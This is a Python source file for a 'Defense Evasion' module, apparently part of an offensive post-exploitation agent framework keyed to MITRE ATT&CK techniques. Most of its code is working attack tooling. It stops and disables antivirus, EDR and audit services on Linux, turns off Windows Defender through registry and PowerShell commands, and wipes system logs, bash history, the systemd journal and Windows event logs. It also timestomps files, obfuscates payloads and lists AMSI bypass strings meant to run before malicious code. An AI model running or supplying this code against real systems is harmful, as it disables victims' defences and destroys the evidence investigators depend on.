#!/usr/bin/env python3
"""
Module: Defense Evasion
MITRE: T1070 (Indicator Removal), T1562 (Impair Defenses), T1574 (Hijack Execution Flow), T1027 (Obfuscated/Stored Files)
"""
import os
import platform
import subprocess
import json
import hashlib
import base64
import tempfile
import shutil
from typing import Dict, Any, List

from agent_base import Module, ModuleResult


class EvasionModule(Module):
    name = "evasion"
    description = "Defense evasion: disable AV/EDR, clear logs, timestomp, obfuscation, process injection, AMSI/ETW bypass"
    mitre_techniques = ["T1070", "T1562", "T1574", "T1027", "T1055", "T1556", "T1572"]
    requires_admin = True
    platform = ["linux", "windows"]

    async def run(self, agent, params: Dict[str, Any] = None) -> ModuleResult:
        params = params or {}
        action = params.get("action", "enum")
        target = params.get("target", "")

        results = {}

        try:
            if platform.system().lower() == "linux":
                if action == "enum":
                    results = await self._enum_linux_evasion()
                elif action == "disable_av":
                    results = await self._disable_av_linux()
                elif action == "clear_logs":
                    results = await self._clear_logs_linux()
                elif action == "timestomp":
                    results = await self._timestomp_linux(target)
                elif action == "hide_process":
                    results = await self._hide_process_linux()
                elif action == "obfuscate":
                    results = await self._obfuscate_payload(params)
                else:
                    results = {"error": f"Unknown action: {action}"}

            elif platform.system().lower() == "windows":
                if action == "enum":
                    results = await self._enum_windows_evasion()
                elif action == "disable_defender":
                    results = await self._disable_defender()
                elif action == "amsi_bypass":
                    results = await self._amsi_bypass()
                elif action == "etw_bypass":
                    results = await self._etw_bypass()
                elif action == "clear_logs":
                    results = await self._clear_logs_windows()
                elif action == "timestomp":
                    results = await self._timestomp_windows(target)
                elif action == "ppid_spoof":
                    results = await self._ppid_spoof(params)
                elif action == "process_injection":
                    results = await self._process_injection(params)
                elif action == "obfuscate":
                    results = await self._obfuscate_payload(params)
                else:
                    results = {"error": f"Unknown action: {action}"}

            return ModuleResult(
                module=self.name,
                success=True,
                output=results,
                mitre_techniques=self.mitre_techniques
            )

        except Exception as e:
            return ModuleResult(
                module=self.name,
                success=False,
                error=str(e)
            )

    # ==================== LINUX ====================

    async def _enum_linux_evasion(self) -> Dict[str, Any]:
        """Enumerate defense evasion opportunities on Linux."""
        results = {
            "av_edr": [],
            "auditd": False,
            "syslog": [],
            "apparmor": False,
            "selinux": False,
            "yama": False,
            "kernel_modules": [],
        }

        # Check for AV/EDR processes
        av_processes = [
            "clamav", "clamd", "freshclam", "savd", "savscan",  # Sophos
            "mcafee", "mfetp", "mfeesp",  # McAfee
            "symantec", "rtscanner", "rtvscand",  # Symantec
            "trendmicro", "ds_agent",  # Trend Micro
            "crowdstrike", "falcon",  # CrowdStrike
            "sentinelone", "sentinelagent",  # SentinelOne
            "carbonblack", "cbagent",  # Carbon Black
            "cylance", "cyagent",  # Cylance
            "cortex", "xdr",  # Palo Alto
            "elastic", "elastic-agent",  # Elastic
            "wazuh", "ossec",  # Wazuh/OSSEC
            "auditd", "audispd",  # Auditd
        ]
        try:
            import psutil
            for proc in psutil.process_iter(['name', 'pid']):
                name = proc.info['name'].lower() if proc.info['name'] else ''
                for av in av_processes:
                    if av in name:
                        results["av_edr"].append({"process": proc.info['name'], "pid": proc.info['pid']})
        except Exception:
            pass

        # Auditd
        try:
            output = subprocess.check_output(["systemctl", "is-active", "auditd"], stderr=subprocess.DEVNULL, text=True)
            results["auditd"] = output.strip() == "active"
        except Exception:
            pass

        # Syslog/rsyslog
        try:
            output = subprocess.check_output(["systemctl", "is-active", "rsyslog"], stderr=subprocess.DEVNULL, text=True)
            results["syslog"].append({"service": "rsyslog", "active": output.strip() == "active"})
        except Exception:
            pass
        try:
            output = subprocess.check_output(["systemctl", "is-active", "syslog-ng"], stderr=subprocess.DEVNULL, text=True)
            results["syslog"].append({"service": "syslog-ng", "active": output.strip() == "active"})
        except Exception:
            pass

        # AppArmor
        try:
            with open("/sys/kernel/security/apparmor/profiles", "r") as f:
                results["apparmor"] = len(f.read().strip()) > 0
        except Exception:
            pass

        # SELinux
        try:
            output = subprocess.check_output(["getenforce"], stderr=subprocess.DEVNULL, text=True)
            results["selinux"] = output.strip() == "Enforcing"
        except Exception:
            pass

        # Yama (ptrace_scope)
        try:
            with open("/proc/sys/kernel/yama/ptrace_scope", "r") as f:
                results["yama"] = int(f.read().strip()) > 0
        except Exception:
            pass

        # Loaded kernel modules
        try:
            output = subprocess.check_output(["lsmod"], stderr=subprocess.DEVNULL, text=True)
            results["kernel_modules"] = output.strip().split('\n')[1:20]
        except Exception:
            pass

        return results

    async def _disable_av_linux(self) -> Dict[str, Any]:
        """Attempt to disable AV/EDR on Linux (requires root)."""
        results = {"actions": []}

        # Stop common AV services
        av_services = [
            "clamav-daemon", "clamav-freshclam",
            "savd", "savprotect",
            "mcafee", "mfetp",
            "symantec", "rtscanner",
            "ds_agent",
            "falcon-sensor",
            "sentinelone",
            "cbagent",
            "cyagent",
            "wazuh-agent",
            "ossec",
            "elastic-agent",
        ]

        for svc in av_services:
            try:
                subprocess.run(["systemctl", "stop", svc], stderr=subprocess.DEVNULL, timeout=10)
                subprocess.run(["systemctl", "disable", svc], stderr=subprocess.DEVNULL, timeout=10)
                results["actions"].append({"service": svc, "stopped": True})
            except Exception:
                results["actions"].append({"service": svc, "stopped": False})

        # Stop auditd
        try:
            subprocess.run(["systemctl", "stop", "auditd"], stderr=subprocess.DEVNULL, timeout=10)
            results["actions"].append({"service": "auditd", "stopped": True})
        except Exception:
            results["actions"].append({"service": "auditd", "stopped": False})

        return results

    async def _clear_logs_linux(self) -> Dict[str, Any]:
        """Clear log files on Linux."""
        results = {"cleared": [], "errors": []}

        log_files = [
            "/var/log/auth.log", "/var/log/secure",
            "/var/log/syslog", "/var/log/messages",
            "/var/log/kern.log", "/var/log/dmesg",
            "/var/log/audit/audit.log",
            "/var/log/wtmp", "/var/log/btmp",
            "/var/log/lastlog",
            "/var/log/faillog",
            "/var/log/cron",
            "/var/log/mail.log", "/var/log/maillog",
            "/var/log/nginx/access.log", "/var/log/nginx/error.log",
            "/var/log/apache2/access.log", "/var/log/apache2/error.log",
            "/var/log/httpd/access_log", "/var/log/httpd/error_log",
            os.path.expanduser("~/.bash_history"),
            "/root/.bash_history",
        ]

        for log_file in log_files:
            try:
                if os.path.exists(log_file):
                    with open(log_file, "w") as f:
                        f.write("")
                    results["cleared"].append(log_file)
            except Exception as e:
                results["errors"].append({"file": log_file, "error": str(e)})

        # Clear journalctl
        try:
            subprocess.run(["journalctl", "--vacuum-time=1s"], stderr=subprocess.DEVNULL, timeout=10)
            results["cleared"].append("systemd_journal")
        except Exception as e:
            results["errors"].append({"file": "systemd_journal", "error": str(e)})

        return results

    async def _timestomp_linux(self, target: str) -> Dict[str, Any]:
        """Modify file timestamps (timestomp)."""
        results = {"target": target, "success": False}

        if not target or not os.path.exists(target):
            return {"error": "Target file not found"}

        # Get reference file timestamps (e.g., /bin/ls)
        ref_file = "/bin/ls"
        if not os.path.exists(ref_file):
            ref_file = "/usr/bin/ls"

        try:
            ref_stat = os.stat(ref_file)
            # Set atime and mtime to reference file
            os.utime(target, (ref_stat.st_atime, ref_stat.st_mtime))
            results["success"] = True
            results["new_atime"] = ref_stat.st_atime
            results["new_mtime"] = ref_stat.st_mtime
        except Exception as e:
            results["error"] = str(e)

        return results

    async def _hide_process_linux(self) -> Dict[str, Any]:
        """Hide process from ps/top (requires root, kernel module)."""
        results = {"note": "Process hiding on Linux requires kernel module (rootkit) or LD_PRELOAD. Not implemented in pure Python."}
        return results

    async def _obfuscate_payload(self, params: Dict[str, Any]) -> Dict[str, Any]:
        """Obfuscate payload (base64, xor, etc.)."""
        payload = params.get("payload", "")
        method = params.get("method", "base64")
        key = params.get("key", "")

        results = {"original_length": len(payload), "method": method}

        if not payload:
            return {"error": "No payload provided"}

        if method == "base64":
            results["obfuscated"] = base64.b64encode(payload.encode()).decode()
        elif method == "base64_gzip":
            import gzip
            compressed = gzip.compress(payload.encode())
            results["obfuscated"] = base64.b64encode(compressed).decode()
        elif method == "xor":
            if not key:
                return {"error": "XOR key required"}
            key_bytes = key.encode()
            payload_bytes = payload.encode()
            obf = bytes([payload_bytes[i] ^ key_bytes[i % len(key_bytes)] for i in range(len(payload_bytes))])
            results["obfuscated"] = base64.b64encode(obf).decode()
        elif method == "rot13":
            import codecs
            results["obfuscated"] = codecs.encode(payload, 'rot_13')
        else:
            results["error"] = f"Unknown method: {method}"

        return results

    # ==================== WINDOWS ====================

    async def _enum_windows_evasion(self) -> Dict[str, Any]:
        """Enumerate defense evasion on Windows."""
        results = {
            "defender": {},
            "amsi": True,
            "etw": True,
            "event_logs": [],
            "av_products": [],
            "firewall": True,
        }

        # Windows Defender status
        try:
            import winreg
            key = winreg.OpenKey(winreg.HKEY_LOCAL_MACHINE, r"SOFTWARE\Microsoft\Windows Defender")
            try:
                val, _ = winreg.QueryValueEx(key, "DisableAntiSpyware")
                results["defender"]["disabled_via_reg"] = val == 1
            except Exception:
                pass
            try:
                val, _ = winreg.QueryValueEx(key, "DisableRealtimeMonitoring")
                results["defender"]["realtime_disabled"] = val == 1
            except Exception:
                pass
        except Exception:
            pass

        # Defender via PowerShell
        try:
            output = subprocess.check_output(["powershell", "-c", "Get-MpPreference | Select-Object DisableRealtimeMonitoring, DisableIOAVProtection, DisableScriptScanning"], stderr=subprocess.DEVNULL, text=True)
            results["defender"]["powershell"] = output.strip()
        except Exception:
            pass

        # Installed AV products (WMI)
        try:
            import wmi
            c = wmi.WMI(namespace="root/SecurityCenter2")
            for av in c.AntiVirusProduct():
                results["av_products"].append({
                    "name": av.displayName,
                    "path": av.pathToSignedProductExe,
                    "enabled": av.productState & 0x1000 == 0x1000,
                })
        except Exception:
            pass

        # Event logs
        try:
            output = subprocess.check_output(["wevtutil", "el"], stderr=subprocess.DEVNULL, text=True)
            results["event_logs"] = output.strip().split('\n')[:20]
        except Exception:
            pass

        # Firewall
        try:
            output = subprocess.check_output(["netsh", "advfirewall", "show", "allprofiles", "state"], stderr=subprocess.DEVNULL, text=True)
            results["firewall"] = "ON" in output
        except Exception:
            pass

        return results

    async def _disable_defender(self) -> Dict[str, Any]:
        """Disable Windows Defender (requires admin)."""
        results = {"actions": []}

        # Registry
        reg_commands = [
            r'reg add "HKLM\SOFTWARE\Microsoft\Windows Defender" /v DisableAntiSpyware /t REG_DWORD /d 1 /f',
            r'reg add "HKLM\SOFTWARE\Microsoft\Windows Defender" /v DisableRealtimeMonitoring /t REG_DWORD /d 1 /f',
            r'reg add "HKLM\SOFTWARE\Microsoft\Windows Defender" /v DisableIOAVProtection /t REG_DWORD /d 1 /f',
            r'reg add "HKLM\SOFTWARE\Microsoft\Windows Defender" /v DisableScriptScanning /t REG_DWORD /d 1 /f',
            r'reg add "HKLM\SOFTWARE\Microsoft\Windows Defender\Real-Time Protection" /v DisableBehaviorMonitoring /t REG_DWORD /d 1 /f',
            r'reg add "HKLM\SOFTWARE\Microsoft\Windows Defender\Real-Time Protection" /v DisableOnAccessProtection /t REG_DWORD /d 1 /f',
            r'reg add "HKLM\SOFTWARE\Microsoft\Windows Defender\Real-Time Protection" /v DisableScanOnRealtimeEnable /t REG_DWORD /d 1 /f',
        ]

        for cmd in reg_commands:
            try:
                subprocess.run(cmd, shell=True, check=True, timeout=10)
                results["actions"].append({"command": cmd, "success": True})
            except Exception as e:
                results["actions"].append({"command": cmd, "success": False, "error": str(e)})

        # PowerShell
        ps_commands = [
            "Set-MpPreference -DisableRealtimeMonitoring $true",
            "Set-MpPreference -DisableIOAVProtection $true",
            "Set-MpPreference -DisableScriptScanning $true",
            "Set-MpPreference -DisableBehaviorMonitoring $true",
            "Set-MpPreference -DisableBlockAtFirstSeen $true",
        ]

        for cmd in ps_commands:
            try:
                subprocess.run(["powershell", "-c", cmd], check=True, timeout=10)
                results["actions"].append({"command": cmd, "success": True})
            except Exception as e:
                results["actions"].append({"command": cmd, "success": False, "error": str(e)})

        return results

    async def _amsi_bypass(self) -> Dict[str, Any]:
        """AMSI bypass techniques (for reference - requires PowerShell execution context)."""
        results = {"techniques": []}

        # AMSI bypass strings (these are for PowerShell context)
        techniques = [
            {"name": "AmsiScanBuffer patch", "code": '[Ref].Assembly.GetType("System.Management.Automation.AmsiUtils").GetField("amsiInitFailed","NonPublic,Static").SetValue($null,$true)'},
            {"name": "AmsiScanBuffer memory patch", "code": '$a=[Ref].Assembly.GetType("System.Management.Automation.AmsiUtils");$b=$a.GetField("amsiContext","NonPublic,Static");$b.SetValue($null,(New-Object IntPtr)(0))'},
            {"name": "AmsiScanBuffer reflection", "code": 'try{$a=[Ref].Assembly.GetType("System.Management.Automation.AmsiUtils");$b=$a.GetField("amsiInitFailed","NonPublic,Static");$b.SetValue($null,$true)}catch{}'},
        ]

        for t in techniques:
            results["techniques"].append(t)

        results["note"] = "These bypasses must be executed in PowerShell context before malicious code runs."

        return results

    async def _etw_bypass(self) -> Dict[str, Any]:
        """ETW bypass techniques."""
        results = {"techniques": []}

        techniques = [
            {"name": "EtwEventWrite patch", "code": 'NtTraceEvent/EtwEventWrite patching via memory manipulation'},
            {"name": "Disable ETW providers", "code": 'logman stop "Microsoft-Windows-DotNETRuntime" -ets'},
        ]

        for t in techniques:
            results["techniques"].append(t)

        results["note"] = "ETW bypass typically requires memory patching in the running process."

        return results

    async def _clear_logs_windows(self) -> Dict[str, Any]:
        """Clear Windows event logs."""
        results = {"cleared": [], "errors": []}

        logs = ["Security", "System", "Application", "Windows PowerShell", "Microsoft-Windows-PowerShell/Operational", "Microsoft-Windows-WMI-Activity/Operational"]

        for log in logs:
            try:
                subprocess.run(["wevtutil", "cl", log], check=True, timeout=10)
                results["cleared"].append(log)
            except Exception as e:
                results["errors"].append({"log": log, "error": str(e)})

        return results

    async def _timestomp_windows(self, target: str) -> Dict[str, Any]:
        """Timestomp on Windows (copy timestamps from reference file)."""
        results = {"target": target, "success": False}

        if not target or not os.path.exists(target):
            return {"error": "Target file not found"}

        ref_file = r"C:\Windows\System32\kernel32.dll"

        try:
            import win32file
            import win32con
            import pywintypes

            # Get reference timestamps
            ref_handle = win32file.CreateFile(ref_file, win32con.GENERIC_READ, win32con.FILE_SHARE_READ, None, win32con.OPEN_EXISTING, 0, None)
            ref_created, ref_accessed, ref_modified = win32file.GetFileTime(ref_handle)
            win32file.CloseHandle(ref_handle)

            # Set target timestamps
            target_handle = win32file.CreateFile(target, win32con.GENERIC_WRITE, win32con.FILE_SHARE_READ, None, win32con.OPEN_EXISTING, 0, None)
            win32file.SetFileTime(target_handle, ref_created, ref_accessed, ref_modified)
            win32file.CloseHandle(target_handle)

            results["success"] = True
        except Exception as e:
            results["error"] = str(e)

        return results

    async def _ppid_spoof(self, params: Dict[str, Any]) -> Dict[str, Any]:
        """Parent Process ID spoofing (requires specific Windows APIs)."""
        results = {"note": "PPID spoofing requires CreateProcess with PROC_THREAD_ATTRIBUTE_PARENT_PROCESS. Use tools like 'ppid_spoof.exe' or custom C#/C++."}
        return results

    async def _process_injection(self, params: Dict[str, Any]) -> Dict[str, Any]:
        """Process injection techniques (placeholder)."""
        results = {"techniques": []}

        techniques = [
            {"name": "Classic DLL Injection", "description": "OpenProcess -> VirtualAllocEx -> WriteProcessMemory -> CreateRemoteThread"},
            {"name": "Process Hollowing", "description": "CreateProcess suspended -> NtUnmapViewOfSection -> VirtualAllocEx -> WriteProcessMemory -> SetThreadContext -> ResumeThread"},
            {"name": "Thread Execution Hijacking", "description": "OpenThread -> SuspendThread -> GetThreadContext -> Modify RIP/EIP -> SetThreadContext -> ResumeThread"},
            {"name": "APC Injection", "description": "QueueUserAPC to target thread"},
            {"name": "Early Bird", "description": "CreateProcess suspended -> QueueUserAPC -> ResumeThread"},
        ]

        for t in techniques:
            results["techniques"].append(t)

        return results


# Export for auto-loading
module = EvasionModule()